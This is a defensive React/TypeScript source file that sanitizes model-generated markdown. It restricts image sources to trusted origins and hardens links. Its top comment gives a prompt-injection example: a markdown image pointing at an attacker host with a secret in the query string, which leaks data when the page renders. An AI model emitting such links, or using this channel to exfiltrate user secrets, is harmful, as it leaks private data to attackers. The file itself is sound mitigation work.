import React from "react";
import { defaultUrlTransform, type Components } from "react-markdown";

// Model-authored markdown is untrusted: a prompt-injected reply can embed
// ![x](https://attacker/?d=<secret>) and the browser GETs it on paint — a
// zero-click exfiltration channel. Every ReactMarkdown that renders model text
// MUST pass BOTH safeUrlTransform (blocks the fetch) and safeMarkdownComponents
// (renders blocked images as inert placeholders, hardens links). The document
// CSP (vite.config.ts) is the backstop; this is the precise layer.

const SUPABASE_ORIGIN = "https://ktzaysdkdkocqhewwtnn.supabase.co";

/** Origins model markdown may load fetched-on-paint resources (images) from. */
export const TRUSTED_MEDIA_ORIGINS: readonly string[] = [SUPABASE_ORIGIN];

function parsed(url: string): URL | null {
  try {
    return new URL(url, typeof window !== "undefined" ? window.location.href : SUPABASE_ORIGIN);
  } catch {
    return null;
  }
}

export function isTrustedMediaUrl(url: string): boolean {
  const u = parsed(url);
  if (!u) return false;
  // data:/blob: carry their payload — nothing is fetched from a third party.
  if (u.protocol === "data:" || u.protocol === "blob:") return true;
  if (typeof window !== "undefined" && u.origin === window.location.origin) return true;
  return TRUSTED_MEDIA_ORIGINS.includes(u.origin);
}

/**
 * react-markdown urlTransform. `key` is the attribute the URL lands in:
 * "src" (auto-fetched on paint → host allowlist) vs "href" (needs a user
 * click → scheme sanitization only, which defaultUrlTransform provides).
 */
export function safeUrlTransform(url: string, key: string): string {
  // In-app page links ("page:29", lib/pageLinks.ts): never fetched or
  // navigated to — the renderer turns them into a button that opens the reader.
  if (key === "href" && /^\s*(?:page|pg|p)\s*:\s*[0-9a-f:/ -]*\d\s*$/i.test(url)) return url.trim();
  const std = defaultUrlTransform(url);
  if (!std) return "";
  if (key === "src") return isTrustedMediaUrl(std) ? std : "";
  return std;
}

export const safeMarkdownComponents: Components = {
  img: ({ src, alt, title }) => {
    if (!src || !isTrustedMediaUrl(String(src))) {
      return (
        <span className="inline-flex items-center gap-1 px-2 py-0.5 rounded bg-surface-container-high/60 border border-outline-variant/20 text-xs text-on-surface-variant align-middle">
          <span className="material-symbols-outlined text-sm leading-none">hide_image</span>
          external image blocked{alt ? `: ${String(alt).slice(0, 60)}` : ""}
        </span>
      );
    }
    return <img src={String(src)} alt={alt || ""} title={title || undefined} loading="lazy" className="max-w-full rounded-lg" />;
  },
  // A page link ("page:29") outside the rich renderer has no reader to open:
  // keep its words, drop the link.
  a: ({ href, children, title }) => /^\s*(?:page|pg|p)\s*:/i.test(String(href || "")) ? <>{children}</> : (
    <a href={href} title={title || undefined} target="_blank" rel="noopener noreferrer nofollow">
      {children}
    </a>
  ),
};

// Chat and notes render through src/components/rich/RichMarkdown.tsx
// (ChatMarkdown / RichMarkdown), which applies both layers above.
